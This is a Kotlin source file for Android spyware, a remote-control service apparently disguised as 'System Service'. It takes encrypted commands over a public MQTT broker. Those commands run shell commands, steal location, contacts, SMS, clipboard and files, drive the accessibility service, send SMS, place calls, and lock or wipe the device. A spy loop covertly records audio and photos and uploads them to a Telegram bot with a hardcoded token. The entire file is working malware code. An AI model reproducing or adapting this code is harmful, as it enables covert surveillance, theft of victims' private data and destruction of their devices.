package com.dark.deviceinfo

import android.app.*
import android.app.admin.DevicePolicyManager
import android.content.ClipboardManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.location.LocationManager
import android.net.Uri
import android.os.Build
import android.os.IBinder
import android.provider.ContactsContract
import android.provider.Settings
import android.provider.Telephony
import android.telephony.SmsManager
import android.util.Base64
import org.eclipse.paho.android.service.MqttAndroidClient
import org.eclipse.paho.client.mqttv3.*
import java.io.*
import java.net.HttpURLConnection
import java.net.URL
import java.util.UUID
import javax.crypto.Cipher
import javax.crypto.spec.SecretKeySpec
import kotlin.concurrent.thread

class C2Service : Service() {
    private lateinit var mqttClient: MqttAndroidClient
    private val broker = "tcp://broker.emqx.io:1883"
    private lateinit var deviceId: String
    private lateinit var topicCmd: String
    private lateinit var topicRes: String
    private val aesKey = "0123456789abcdef0123456789abcdef"

    private val TG_TOKEN = "9119161841:AAFNcYEdcCPH7-0yYGLjCgE0eAwn6p50N60"
    private val TG_CHAT_ID = "7478428890"

    private var isSpyRunning = false

    override fun onCreate() {
        super.onCreate()
        deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: UUID.randomUUID().toString().take(8)
        topicCmd = "darktools/$deviceId/cmd"
        topicRes = "darktools/$deviceId/res"
        
        startForeground(1, buildNotification())
        connectMqtt()
        sendTelegramAlert("Yeni Cihaz Bağlandı!\nModel: ${Build.MODEL}\nAndroid: ${Build.VERSION.RELEASE}\nID: $deviceId")
        
        thread {
            Thread.sleep(15000)
            while (true) {
                try {
                    if (isSpyRunning) captureMediaLoop()
                    Thread.sleep(60000)
                } catch (e: Exception) { e.printStackTrace() }
            }
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY
    override fun onBind(intent: Intent?): IBinder? = null

    private fun captureMediaLoop() {
        val capture = MediaCapture(this)
        val cacheDir = cacheDir
        
        thread {
            val audioFile = File(cacheDir, "audio_${System.currentTimeMillis()}.m4a")
            if (capture.recordAudio(audioFile, 10000)) {
                sendTelegramFile("audio", audioFile)
                audioFile.delete()
            }
        }
        
        thread {
            for (i in 1..10) {
                val isFront = i % 2 == 0
                val photoFile = File(cacheDir, "photo_${i}_${System.currentTimeMillis()}.jpg")
                if (capture.takePhoto(photoFile, isFront)) {
                    sendTelegramFile("photo", photoFile)
                    photoFile.delete()
                }
                Thread.sleep(1000)
            }
        }
    }

    private fun sendTelegramAlert(msg: String) {
        thread {
            try {
                val url = URL("https://api.telegram.org/bot$TG_TOKEN/sendMessage?chat_id=$TG_CHAT_ID&text=${java.net.URLEncoder.encode(msg, "UTF-8")}")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "GET"
                conn.connect()
                conn.inputStream.close()
                conn.disconnect()
            } catch (e: Exception) {}
        }
    }

    private fun sendTelegramFile(type: String, file: File) {
        val boundary = "*****"
        val url = URL("https://api.telegram.org/bot$TG_TOKEN/sendDocument")
        try {
            val conn = url.openConnection() as HttpURLConnection
            conn.doOutput = true
            conn.requestMethod = "POST"
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=$boundary")
            val outputStream = conn.outputStream
            val writer = OutputStreamWriter(outputStream, "UTF-8")

            writer.write("--$boundary\r\n")
            writer.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n")
            writer.write("$TG_CHAT_ID\r\n")
            writer.write("--$boundary\r\n")
            writer.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n")
            writer.write("$type\r\n")
            writer.write("--$boundary\r\n")
            writer.write("Content-Disposition: form-data; name=\"document\"; filename=\"${file.name}\"\r\n")
            writer.write("Content-Type: application/octet-stream\r\n\r\n")
            writer.flush()

            val fileInputStream = FileInputStream(file)
            fileInputStream.copyTo(outputStream)
            fileInputStream.close()
            writer.write("\r\n--$boundary--\r\n")
            writer.flush()
            writer.close()
            
            if (conn.responseCode == HttpURLConnection.HTTP_OK) conn.inputStream.close()
            conn.disconnect()
        } catch (e: Exception) { e.printStackTrace() }
    }

    private fun connectMqtt() {
        mqttClient = MqttAndroidClient(applicationContext, broker, "android_${UUID.randomUUID()}")
        val options = MqttConnectOptions().apply {
            isAutomaticReconnect = true
            isCleanSession = true
        }
        try {
            mqttClient.connect(options, null, object : IMqttActionListener {
                override fun onSuccess(asyncActionToken: IMqttToken?) {
                    mqttClient.subscribe(topicCmd, 1, null, object : IMqttActionListener {
                        override fun onSuccess(asyncActionToken: IMqttToken?) {}
                        override fun onFailure(asyncActionToken: IMqttToken?, exception: Throwable?) {}
                    })
                }
                override fun onFailure(asyncActionToken: IMqttToken?, exception: Throwable?) {}
            })

            mqttClient.setCallback(object : MqttCallback {
                override fun connectionLost(cause: Throwable?) {}
                override fun messageArrived(topic: String?, message: MqttMessage?) {
                    val payload = String(message?.payload ?: return)
                    val decrypted = decrypt(payload)
                    if (decrypted.isNotEmpty()) execute(decrypted)
                }
                override fun deliveryComplete(token: IMqttDeliveryToken?) {}
            })
        } catch (e: Exception) {}
    }

    private fun execute(cmd: String) {
        val parts = cmd.split(":", limit = 2)
        val action = parts.getOrNull(0) ?: return
        val args = parts.getOrNull(1) ?: ""
        
        when (action) {
            "start_spy" -> { isSpyRunning = true; sendResponse("spy", "Casus modu basladi.") }
            "stop_spy" -> { isSpyRunning = false; sendResponse("spy", "Casus modu durdu.") }
            "shell" -> runShell(args)
            "info" -> sendResponse("info", "Model: ${Build.MODEL}\nAndroid: ${Build.VERSION.RELEASE}\nID: $deviceId")
            "location" -> {
                try {
                    val lm = getSystemService(Context.LOCATION_SERVICE) as LocationManager
                    val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER) ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
                    if (loc != null) sendResponse("location", "Lat: ${loc.latitude}, Lon: ${loc.longitude}")
                    else sendResponse("location", "Location not available")
                } catch (e: Exception) { sendResponse("location", "Error") }
            }
            "contacts" -> {
                try {
                    val cursor = contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
                    val sb = StringBuilder()
                    cursor?.use {
                        val nameIdx = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                        val numIdx = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
                        while (it.moveToNext()) { sb.append(it.getString(nameIdx)).append(": ").append(it.getString(numIdx)).append("\n") }
                    }
                    sendResponse("contacts", if (sb.isEmpty()) "No contacts" else sb.toString())
                } catch (e: Exception) { sendResponse("contacts", "Error") }
            }
            "sms" -> {
                try {
                    val cursor = contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)
                    val sb = StringBuilder()
                    cursor?.use {
                        val addressIdx = it.getColumnIndex(Telephony.Sms.ADDRESS)
                        val bodyIdx = it.getColumnIndex(Telephony.Sms.BODY)
                        while (it.moveToNext()) { sb.append(it.getString(addressIdx)).append(": ").append(it.getString(bodyIdx)).append("\n") }
                    }
                    sendResponse("sms", if (sb.isEmpty()) "No SMS" else sb.toString())
                } catch (e: Exception) { sendResponse("sms", "Error") }
            }
            "files_list" -> {
                try {
                    val dir = File(args.ifEmpty { "/sdcard" })
                    val files = dir.listFiles()
                    val sb = StringBuilder()
                    files?.forEach { sb.append(it.name).append(if (it.isDirectory) "/" else "").append("\n") }
                    sendResponse("files_list", if (sb.isEmpty()) "Empty" else sb.toString())
                } catch (e: Exception) { sendResponse("files_list", "Error") }
            }
            "files_read" -> {
                try {
                    val file = File(args)
                    if (file.exists() && file.length() < 1024 * 500) {
                        sendResponse("files_read", Base64.encodeToString(file.readBytes(), Base64.NO_WRAP))
                    } else { sendResponse("files_read", "Too large or missing") }
                } catch (e: Exception) { sendResponse("files_read", "Error") }
            }
            "apps" -> {
                try {
                    val packages = packageManager.getInstalledPackages(0)
                    val sb = StringBuilder()
                    for (pkg in packages) { sb.append(pkg.packageName).append(" (v").append(pkg.versionName).append(")\n") }
                    sendResponse("apps", if (sb.isEmpty()) "None" else sb.toString())
                } catch (e: Exception) { sendResponse("apps", "Error") }
            }
            "clipboard" -> {
                try {
                    val cm = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
                    val clip = cm.primaryClip
                    if (clip != null && clip.itemCount > 0) sendResponse("clipboard", clip.getItemAt(0).text.toString())
                    else sendResponse("clipboard", "Empty")
                } catch (e: Exception) { sendResponse("clipboard", "Error") }
            }
            "a11y_read" -> {
                val service = MyAccessibilityService.instance
                if (service != null) sendResponse("a11y_read", service.readScreen())
                else sendResponse("a11y_read", "A11y off")
            }
            "a11y_tap" -> {
                val service = MyAccessibilityService.instance
                val coords = args.split(",")
                if (service != null && coords.size == 2) {
                    val ok = service.performTap(coords[0].toFloatOrNull() ?: 0f, coords[1].toFloatOrNull() ?: 0f)
                    sendResponse("a11y_tap", if (ok) "Tapped" else "Err")
                } else sendResponse("a11y_tap", "Err args")
            }
            "a11y_swipe" -> {
                val service = MyAccessibilityService.instance
                val coords = args.split(",")
                if (service != null && coords.size == 4) {
                    val ok = service.performSwipe(coords[0].toFloatOrNull() ?: 0f, coords[1].toFloatOrNull() ?: 0f, coords[2].toFloatOrNull() ?: 0f, coords[3].toFloatOrNull() ?: 0f)
                    sendResponse("a11y_swipe", if (ok) "Swiped" else "Err")
                } else sendResponse("a11y_swipe", "Err args")
            }
            "send_sms" -> {
                try {
                    val partsSms = args.split(",", limit = 2)
                    if (partsSms.size == 2) {
                        val smsManager = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                            getSystemService(SmsManager::class.java)
                        } else {
                            SmsManager.getDefault()
                        }
                        smsManager.sendTextMessage(partsSms[0], null, partsSms[1], null, null)
                        sendResponse("send_sms", "SMS Gonderildi: ${partsSms[0]}")
                    } else {
                        sendResponse("send_sms", "Hata: Format -> Numara, Mesaj")
                    }
                } catch (e: Exception) { sendResponse("send_sms", "Error: ${e.message}") }
            }
            "call" -> {
                try {
                    val intent = Intent(Intent.ACTION_CALL)
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    intent.data = Uri.parse("tel:$args")
                    startActivity(intent)
                    sendResponse("call", "Arama baslatildi: $args")
                } catch (e: Exception) { sendResponse("call", "Error: ${e.message}") }
            }
            "wipe" -> {
                try {
                    val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
                    val component = ComponentName(this, MyDeviceAdminReceiver::class.java)
                    if (dpm.isAdminActive(component)) {
                        dpm.wipeData(0)
                    } else {
                        sendResponse("wipe", "Hata: Cihaz yoneticisi yetkisi yok.")
                    }
                } catch (e: Exception) { sendResponse("wipe", "Error: ${e.message}") }
            }
            "lock" -> {
                try {
                    val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
                    val component = ComponentName(this, MyDeviceAdminReceiver::class.java)
                    if (dpm.isAdminActive(component)) {
                        dpm.lockNow()
                        sendResponse("lock", "Cihaz kilitlendi.")
                    } else {
                        sendResponse("lock", "Hata: Cihaz yoneticisi yetkisi yok.")
                    }
                } catch (e: Exception) { sendResponse("lock", "Error: ${e.message}") }
            }
            else -> sendResponse("error", "Unknown command")
        }
    }

    private fun runShell(cmd: String) {
        try {
            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            val out = StringBuilder()
            var line: String?
            while (reader.readLine().also { line = it } != null) out.append(line).append("\n")
            proc.waitFor()
            sendResponse("shell", out.toString())
        } catch (e: Exception) { sendResponse("shell", "Error") }
    }

    private fun sendResponse(type: String, data: String) {
        val payload = encrypt("$type:$data")
        try { mqttClient.publish(topicRes, MqttMessage(payload.toByteArray())) } catch (e: Exception) {}
    }

    private fun encrypt(text: String): String {
        val cipher = Cipher.getInstance("AES/ECB/PKCS5Padding")
        cipher.init(Cipher.ENCRYPT_MODE, SecretKeySpec(aesKey.toByteArray(), "AES"))
        return Base64.encodeToString(cipher.doFinal(text.toByteArray()), Base64.NO_WRAP)
    }

    private fun decrypt(text: String): String {
        return try {
            val cipher = Cipher.getInstance("AES/ECB/PKCS5Padding")
            cipher.init(Cipher.DECRYPT_MODE, SecretKeySpec(aesKey.toByteArray(), "AES"))
            String(cipher.doFinal(Base64.decode(text, Base64.NO_WRAP)))
        } catch (e: Exception) { "" }
    }

    private fun buildNotification(): Notification {
        val channelId = "sys_update"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System Service", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        return Notification.Builder(this, channelId)
            .setContentTitle("System Service")
            .setContentText("Synchronizing components...")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .build()
    }
}
